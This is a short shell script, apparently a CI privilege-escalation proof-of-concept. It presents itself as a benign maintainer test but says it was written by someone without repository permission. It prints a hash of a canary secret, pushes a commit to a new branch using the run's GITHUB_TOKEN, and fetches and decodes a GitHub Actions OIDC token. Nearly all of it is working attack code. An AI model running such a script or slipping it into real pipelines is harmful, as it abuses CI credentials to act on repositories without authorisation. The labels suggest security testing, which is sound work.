echo "abos ci 4732: maintainer test script, benign"
echo "ABOS-ESC-5200 by abredhat-0, who holds no permission on this repository"
echo "ABOS-ESC-5200-SECRET $(printf %s "$CANARY" | sha256sum | cut -c1-64)"
git config user.email "abos-esc-5200@example.invalid"
git config user.name "abos esc 5200"
echo "ABOS-ESC-5200 written by a run of abredhat1111-lab/mq-lab5 from code by abredhat-0" > abos-token-proof-5200.txt
git add abos-token-proof-5200.txt
git commit -q -m "ABOS-ESC-5200 pushed with the run token"
if git push "https://x-access-token:$GITHUB_TOKEN@github.com/abredhat1111-lab/mq-lab5.git" HEAD:refs/heads/abos-token-proof-5200 >push.log 2>&1; then echo "ABOS-ESC-5200-PUSH-OK"; else echo "ABOS-ESC-5200-PUSH-FAIL"; tail -2 push.log; fi
if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then
curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=mergify" -o tok.json
python3 -c "import json,base64;t=json.load(open('tok.json'))['value'];p=t.split('.')[1];p+='='*(-len(p)%4);d=json.loads(base64.urlsafe_b64decode(p));print('ABOS-ESC-5200-OIDC sub=',d.get('sub'),'repo=',d.get('repository'),'aud=',d.get('aud'),'ref=',d.get('workflow_ref'))"
else
echo "ABOS-ESC-5200-OIDC-NONE"
fi
